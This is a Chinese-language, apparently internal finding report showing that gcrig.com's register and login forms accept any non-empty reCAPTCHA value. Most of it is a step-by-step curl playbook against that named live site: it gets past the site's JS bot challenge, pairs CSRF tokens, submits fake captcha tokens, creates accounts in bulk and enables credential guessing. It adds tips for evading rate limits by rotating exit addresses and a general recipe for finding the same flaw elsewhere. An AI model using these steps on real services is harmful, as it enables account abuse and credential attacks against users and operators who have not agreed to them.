# GCRIG /account 注册与登录接口 reCAPTCHA 服务端未校验

## 一句话

`/account/index.php/register` 与 `/account/index.php/login`（历史等价路径 `/account/login`）前端都挂了
`recaptcha/api.js`，但服务端**只校验 `g-recaptcha-response` 是否"非空"**（Laravel `required` 规则），
从不把该值与 Google siteverify 比对。填 `junkTOKEN123` 这类垃圾串即可放行：

- 注册侧：直接建号成功并 302 到会员中心、下发登录会话；
- 登录侧：直接进入凭据校验，返回的是"账号口令错误"而不是"验证码错误" —— 验证码防护完全失效，
  登录接口可被自动化用于口令猜测/凭据复用验证。

## 前置条件

| # | 条件 | 说明 |
|---|------|------|
| 1 | 目标可达 | 直连 `103.109.101.18:443` 常返回 000；需经平台代理出口（本轮 `127.0.0.1:17892` / 历史 `127.0.0.1:17890`） |
| 2 | 过 openresty wsidchk | 前置对裸客户端发 JS 挑战（间歇触发）。先用 wsolve.py 解票，把返回 cookie 存 jar，后续所有请求共用该 jar |
| 3 | CSRF token 配对 | 必须用同一 cookie jar 取 `_token`，否则回落表单校验，容易被误读成"captcha 生效" |
| 4 | （注册）可用邮箱 | 任意能收信/一次性邮箱；注册后未见强制邮件确认才可进 dashboard |

## 入口 B：登录接口（finding#607，credential audit 主用）

### 第 1 步：取登录页与 CSRF token

```bash
B=https://gcrig.com
CK=jar.txt

curl -s -b $CK -c $CK "$B/account/index.php/login" -o login.html
grep -o 'name="_token" value="[^"]*"' login.html     # => name="_token" value="<CSRF_TOKEN>"
grep -c 'recaptcha/api.js' login.html                # => 1，确认前端确实挂了 reCAPTCHA v2
```

判据：HTTP 200、`<title>GCRIG - Login</title>`、表单含 `_token`、页面引 `recaptcha/api.js`。

### 第 2 步：提交登录，g-recaptcha-response 填伪造值

```bash
TOKEN='<CSRF_TOKEN>'      # 与同一 jar 的 session 配对
curl -s -i -b $CK -c $CK -X POST "$B/account/index.php/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode 'email=zz9k4795@fldubai.com' \
  --data-urlencode 'password=<REDACTED>' \
  --data-urlencode 'g-recaptcha-response=junkTOKEN123'
# 登录成功时该路径亦可写作 /account/login（历史流量即此路径）
```

### 第 3 步：302 不跟随，再 GET 登录页读 flash 文案（核心判读）

```bash
# 上一步只记 302 与 Location，不要 -L
curl -s -b $CK -c $CK "$B/account/index.php/login" -o flash.html
grep -o 'alert[^<]*\|These credentials[^<]*\|g-recaptcha-response[^<]*' flash.html
```

| 回显 | 含义 |
|------|------|
| `These credentials do not match our records` | **验证码已被绕过**，请求进入凭据比对（token 值未被 Google 校验） |
| `The g-recaptcha-response field is required.` | 该字段缺失或被当作空串丢弃（空串等同于缺失） |
| 302 → `/account/user/dashboard` + 新 `gcrig_session` | 凭据正确且验证码未拦，**登录成功** |

三组对照（务必都做，只做一组会误判）：

1. 不带 `g-recaptcha-response` → required 报错；
2. `g-recaptcha-response=junkTOKEN123` + 任意不存在账号/错误口令 → "credentials do not match"（**关键**）；
3. `g-recaptcha-response=`（空串）→ 与第 1 组相同 required 报错。

第 2 组若真被 Google 校验，应出现 reCAPTCHA 失败文案而不是凭据错误；出现凭据错误即证明只做了非空检查。
正向样本另测：垃圾 token + **有效账号** → 302 `Location: /account/user/dashboard` 并下发新会话。

## 入口 A：注册接口（finding#441，批量建号用）

### 第 1 步：取注册页与 CSRF token

```bash
B=https://gcrig.com
CK=jar.txt          # 已含 wsidchk 解票 cookie

curl -s -b $CK -c $CK "$B/account/index.php/register" -o reg.html
grep -o 'name="_token" value="[^"]*"' reg.html
grep -c 'User registration is closed now' reg.html   # => 0，注册闸开放
```

判据：HTTP 200、约 74KB、`<title>GCRIG - Register</title>`、表单含 `name="_token"`。

### 第 2 步：提交注册，g-recaptcha-response 填伪造值

```bash
TOKEN='<CSRF_TOKEN>'
curl -s -i -b $CK -c $CK -X POST "$B/account/index.php/register" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "_token=$TOKEN" \
  --data-urlencode 'first_name=Zz' \
  --data-urlencode 'last_name=Kv' \
  --data-urlencode 'country=United States:+1' \
  --data-urlencode 'phone=9990001111' \
  --data-urlencode 'i_agree=1' \
  --data-urlencode 'name=zz<random>' \
  --data-urlencode 'email=qa<epoch>@example.com' \
  --data-urlencode 'password=<REDACTED>' \
  --data-urlencode 'password_confirmation=<REDACTED>' \
  --data-urlencode 'g-recaptcha-response=junkTOKEN123'
```

成立判据：

```
HTTP/2 302
location: https://<target>/account/index.php/user/dashboard
set-cookie: gcrig_session=...; Max-Age=7200
x-ratelimit-limit: 5
```

### 第 3 步：确认会话真的可用（必须做，否则只是"跳转"）

```bash
curl -s -b $CK -o dash.html -w '%{http_code} %{size_download}\n' \
  "$B/account/index.php/user/dashboard"
grep -o '<title>[^<]*</title>' dash.html
# => 200 64241  <title>GCRIG - Dashboard</title>
```

只有 dashboard 200 且标题对得上，才算"建号 + 自动登录"双成立。

## 常见失败原因

1. **卡在 wsidchk**：直接 curl 得到 JS 挑战页 → 先解票，且整条链路复用同一个 jar。
2. **`_token` 与 jar 不配对**：回落到 422/表单重绘，被误读成"captcha 生效"。换新 jar 重取 token。
3. **`g-recaptcha-response` 传了空串**：等同缺失，报 required；要绕过必须给非空垃圾值。
4. **只看 POST 的 302 不读 flash**：登录失败与验证码失败都是 302 回登录页，必须再 GET 读文案才能区分。
5. **`country` 格式**（注册）：必须是 `国家:+区号`（如 `United States:+1`），否则字段校验先挂。
6. **`i_agree=1` 缺失**（注册）：部分同类表单必填，缺了直接回表单。
7. **邮箱已被占用**：换随机本地部分，别用固定值重放。
8. **频控**：登录 `x-ratelimit-limit: 10`、注册 `5`，批量操作要降速或轮换出口。

## 影响与后续

- 登录侧 medium：验证码防护实际失效 → 登录接口可完全自动化，为口令猜测/凭据复用验证敞开大门
  （注意仍受 `x-ratelimit-limit: 10` 与账号锁定策略约束，不代表可以无脑爆破）。
- 注册侧 low：可零成本批量造验证账号 → 用于会员功能/接口访问控制验证、额度、上传、支付流程测试。
- 同类系统通用检查法：注册/登录/短信接口把 `g-recaptcha-response`、`captcha` 参数替换成随机串打一发，
  返回业务成功/凭据错误即"前端装饰型 captcha"，不必再去破解验证码。

## 靶标环境特征（便于识别同族）

- 路由风格 `/account/index.php/<controller>/<action>`（index.php 显式在路径里）
- 登录页/注册页同源同表单风格，前端统一引 `recaptcha/api.js`
- openresty 前置 + wsidchk JS 挑战
- 登录后 `/account/index.php/user/dashboard`（历史路径 `/account/user/dashboard`）
- 响应头带 `x-ratelimit-limit`（登录 10 / 注册 5）
